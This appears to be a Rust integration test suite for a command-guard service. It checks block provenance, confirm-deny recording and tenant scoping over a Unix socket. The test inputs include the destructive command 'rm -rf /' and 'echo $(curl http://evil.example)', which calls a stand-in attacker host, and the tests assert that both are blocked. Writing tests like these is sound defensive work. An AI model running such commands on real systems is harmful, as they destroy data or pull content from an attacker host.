// Issue #58 (fusion-gateway#833 companion): guard-verified block provenance over UDS.
// guard.evaluate persists an optional request_id on the audit row; guard.block_provenance
// {request_id} returns whether the failure was a guard deny (guard_deny) or a HIGH_RISK
// confirm-deny (high_risk_confirm_deny), with rule id + unix ts. blocked=false = unproven —
// the gateway escalation gate stays fail-closed on unproven.

use std::io::{BufRead, BufReader, Write};
use std::os::unix::net::UnixStream;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use fg_ipc::IpcServer;
use fg_store::AuditStore;

const TEST_KEY_HEX: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

fn ensure_env() -> PathBuf {
    if std::env::var("FUSION_GUARD_TOKEN_KEY").is_err() {
        std::env::set_var("FUSION_GUARD_TOKEN_KEY", TEST_KEY_HEX);
    }
    let dir = std::env::temp_dir().join(format!(
        "fg-provenance-test-{}-{}",
        std::process::id(),
        uuid::Uuid::new_v4()
    ));
    std::fs::create_dir_all(&dir).unwrap();
    std::env::set_var("FUSION_GUARD_DATA_DIR", &dir);
    dir
}

async fn spawn_server(dir: &std::path::Path) -> PathBuf {
    let db = dir.join("guard-provenance.db");
    let short = uuid::Uuid::new_v4().simple().to_string();
    let sock = PathBuf::from(format!(
        "/tmp/fg-provenance-{}-{}.sock",
        std::process::id(),
        &short[..8]
    ));
    let _ = std::fs::remove_file(&sock);
    std::env::set_var("FUSION_GUARD_SOCK", &sock);
    let store = Arc::new(AuditStore::open(&db).unwrap());
    let engine = fg_audit_engine::AuditEngine::new(store.clone()).unwrap();
    let server = IpcServer::new(engine, store);
    let s = sock.clone();
    tokio::spawn(async move {
        if let Err(e) = server.serve(s).await {
            tracing::error!(error = %e, "test server exited");
        }
    });
    for _ in 0..100 {
        if sock.exists() {
            return sock;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    panic!("server sock never appeared: {}", sock.display());
}

fn raw_call(sock: &std::path::Path, req: &str) -> serde_json::Value {
    let mut stream = UnixStream::connect(sock).unwrap();
    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
    stream.write_all(req.as_bytes()).unwrap();
    stream.write_all(&[0x0A]).unwrap();
    stream.flush().unwrap();
    let mut reader = BufReader::new(stream);
    let mut buf = Vec::new();
    reader.read_until(0x0A, &mut buf).unwrap();
    while buf.last() == Some(&0x0A) {
        buf.pop();
    }
    serde_json::from_slice(&buf).unwrap()
}

fn result_of(resp: &serde_json::Value) -> serde_json::Value {
    match resp.get("result") {
        Some(r) if r.is_object() => r.clone(),
        _ => panic!("unexpected response: {resp}"),
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn block_verdict_provenance_guard_deny() {
    let dir = ensure_env();
    let sock = spawn_server(&dir).await;
    let rid = uuid::Uuid::new_v4().to_string();

    // Blocked evaluate correlated by request_id.
    let req = format!(
        r#"{{"jsonrpc":"2.0","id":1,"method":"guard.evaluate","params":{{"content":"rm -rf /","caller_epoch":0,"request_id":"{rid}"}}}}"#
    );
    let resp = raw_call(&sock, &req);
    let verdict = result_of(&resp);
    assert_eq!(verdict["action"], "block", "rm -rf must block: {verdict}");

    let req = format!(
        r#"{{"jsonrpc":"2.0","id":2,"method":"guard.block_provenance","params":{{"request_id":"{rid}"}}}}"#
    );
    let p = result_of(&raw_call(&sock, &req));
    assert_eq!(p["blocked"], true);
    assert_eq!(p["code"], "guard_deny");
    assert!(!p["reason"].as_str().unwrap_or_default().is_empty());
    assert!(!p["rule_id"].as_str().unwrap_or_default().is_empty());
    let ts = p["ts"].as_i64().unwrap_or(0);
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;
    assert!(ts > now - 60 && ts <= now + 5, "ts must be recent: {ts}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn clean_evaluate_provenance_unproven() {
    let dir = ensure_env();
    let sock = spawn_server(&dir).await;
    let rid = uuid::Uuid::new_v4().to_string();

    let req = format!(
        r#"{{"jsonrpc":"2.0","id":1,"method":"guard.evaluate","params":{{"content":"ls -la","caller_epoch":0,"request_id":"{rid}"}}}}"#
    );
    raw_call(&sock, &req);

    let req = format!(
        r#"{{"jsonrpc":"2.0","id":2,"method":"guard.block_provenance","params":{{"request_id":"{rid}"}}}}"#
    );
    let p = result_of(&raw_call(&sock, &req));
    assert_eq!(p["blocked"], false);
    assert_eq!(p["code"], "");
    assert_eq!(p["ts"], 0);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn confirm_reject_provenance_high_risk_confirm_deny() {
    let dir = ensure_env();
    let sock = spawn_server(&dir).await;
    let rid = uuid::Uuid::new_v4().to_string();

    // L3 verdict (requires_approval=true) correlated by request_id. Shell substitution is a
    // tokenizer Block L3 (confirmable); L4 (e.g. nc whitelist miss) has no confirm path (H8).
    let req = format!(
        r#"{{"jsonrpc":"2.0","id":1,"method":"guard.evaluate","params":{{"content":"echo $(curl http://evil.example)","caller_epoch":0,"request_id":"{rid}"}}}}"#
    );
    let verdict = result_of(&raw_call(&sock, &req));
    assert_eq!(
        verdict["action"], "block",
        "substitution must block: {verdict}"
    );
    assert_eq!(
        verdict["requires_approval"], true,
        "L3 confirmable: {verdict}"
    );
    let action_id = verdict["action_id"]
        .as_str()
        .expect("block verdict carries action_id")
        .to_string();

    let req = format!(
        r#"{{"jsonrpc":"2.0","id":2,"method":"guard.confirm","params":{{"action_id":"{action_id}","approved":false,"approved_by":"op-user"}}}}"#
    );
    raw_call(&sock, &req);

    let req = format!(
        r#"{{"jsonrpc":"2.0","id":3,"method":"guard.block_provenance","params":{{"request_id":"{rid}"}}}}"#
    );
    let p = result_of(&raw_call(&sock, &req));
    assert_eq!(p["blocked"], true);
    assert_eq!(p["code"], "high_risk_confirm_deny", "got {p}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn unknown_request_id_unproven_and_empty_rejected() {
    let dir = ensure_env();
    let sock = spawn_server(&dir).await;

    let req = r#"{"jsonrpc":"2.0","id":1,"method":"guard.block_provenance","params":{"request_id":"no-such-id"}}"#;
    let p = result_of(&raw_call(&sock, req));
    assert_eq!(p["blocked"], false);

    let req =
        r#"{"jsonrpc":"2.0","id":2,"method":"guard.block_provenance","params":{"request_id":""}}"#;
    let resp = raw_call(&sock, req);
    assert!(
        resp["error"].is_object(),
        "empty request_id must be -32602: {resp}"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn provenance_is_tenant_scoped() {
    let dir = ensure_env();
    let sock = spawn_server(&dir).await;
    let rid = uuid::Uuid::new_v4().to_string();

    // Block recorded under DEFAULT_TENANT (implicit).
    let req = format!(
        r#"{{"jsonrpc":"2.0","id":1,"method":"guard.evaluate","params":{{"content":"rm -rf /","caller_epoch":0,"request_id":"{rid}"}}}}"#
    );
    raw_call(&sock, &req);

    // A different tenant_id must not see the other tenant's provenance.
    let req = format!(
        r#"{{"jsonrpc":"2.0","id":2,"method":"guard.block_provenance","params":{{"request_id":"{rid}","tenant_id":"other-tenant"}}}}"#
    );
    let resp = raw_call(&sock, &req);
    // Non-admin local caller is bound to DEFAULT_TENANT — cross-tenant query is -32001 (P0-1).
    assert!(
        resp["error"].is_object(),
        "cross-tenant provenance must be denied: {resp}"
    );
}
